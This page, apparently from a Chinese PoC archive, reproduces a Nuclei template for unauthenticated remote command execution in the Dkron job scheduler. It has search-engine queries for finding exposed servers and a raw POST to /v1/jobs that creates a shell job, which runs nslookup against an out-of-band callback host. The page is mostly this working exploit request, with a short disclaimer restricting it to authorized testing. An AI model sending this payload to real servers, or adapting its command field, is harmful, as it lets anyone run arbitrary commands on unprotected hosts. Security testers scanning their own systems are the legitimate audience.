---
title: 'dkron-unauth-rce: Dkron - Unauthenticated Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Dkron
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/dkron-unauth-rce.yaml
biupoc_url: https://poc.biu.life/ti/gXYCDfh2j7zNzOAAfZCeJQS6FDV_kn8JCcaTbNQUCAawPsTWfHAie_M403Q7JebB-1H4TPV2VaFQg8ATcwpYP3LEVBAk7wfUoSq_eKmUl2bXGYvj
references:
- https://s4e.io/tools/dkron-unauthenticated-rce-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.9
- https://cve.imfht.com/poc_detail/13d0a8923c3b33ee5144dcfcb94f80b60e782982
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/dkron-unauth-rce.yaml
- https://br.linkedin.com/in/%C3%ADcaro-torres-63631945
---

# dkron-unauth-rce: Dkron - Unauthenticated Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gXYCDfh2j7zNzOAAfZCeJQS6FDV_kn8JCcaTbNQUCAawPsTWfHAie_M403Q7JebB-1H4TPV2VaFQg8ATcwpYP3LEVBAk7wfUoSq_eKmUl2bXGYvj) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dkron
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An exposed Dkron server, a distributed and fault-tolerant job scheduling system for cloud-native environments, was found vulnerable to unauthenticated remote command execution (RCE).This flaw allowed attackers to execute arbitrary commands on the host without authentication.

## PoC

```yaml
id: dkron-unauth-rce

info:
  name: Dkron - Unauthenticated Remote Command Execution
  author: icarot
  severity: high
  description: |
    An exposed Dkron server, a distributed and fault-tolerant job scheduling system for cloud-native environments, was found vulnerable to unauthenticated remote command execution (RCE).This flaw allowed attackers to execute arbitrary commands on the host without authentication.
  reference:
    - https://github.com/distribworks/dkron/
  metadata:
    verified: true
    fofa-query: title="Dkron"
    shodan-query: title:"Dkron"
  tags: dkron,unauth,rce,oast,obb,vuln

variables:
  string: "{{to_lower(rand_text_alpha(5))}}"

http:
  - raw:
      - |
        POST /v1/jobs HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json

        {"ephemeral":true,"disabled":false,"name":"{{string}}","schedule":"@every 1s","executor":"shell","executor_config":{"command":"nslookup  {{string}}.{{interactsh-url}}","cwd":"/tmp/","env":"ENV_VAR=va1,ANOTHER_ENV_VAR=var2","shell":"true","timeout":"10s"},"retries":null}

    matchers:
      - type: dsl
        dsl:
          - "contains(interactsh_protocol, 'dns')"
          - "contains(content_type, 'application/json')"
          - "contains_all(body, 'success_count','owner_email')"
          - "status_code == 201"
        condition: and
# digest: 4a0a00473045022100da12d93d865c0551b086689ee0a8b31c096588ffcecfee17f015efed848a6ad102201e07bc011f5c04056eede63980b550e2a7ff5f1214bd35d95f7cdb20a042334d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dkron-unauth-rce-dkron-unauthenticated-remote-command-execution.yaml`](../../pocs/2025/2025_dkron-unauth-rce-dkron-unauthenticated-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/dkron-unauth-rce.yaml
- https://s4e.io/tools/dkron-unauthenticated-rce-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.9
- https://cve.imfht.com/poc_detail/13d0a8923c3b33ee5144dcfcb94f80b60e782982
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/dkron-unauth-rce.yaml
- https://br.linkedin.com/in/%C3%ADcaro-torres-63631945
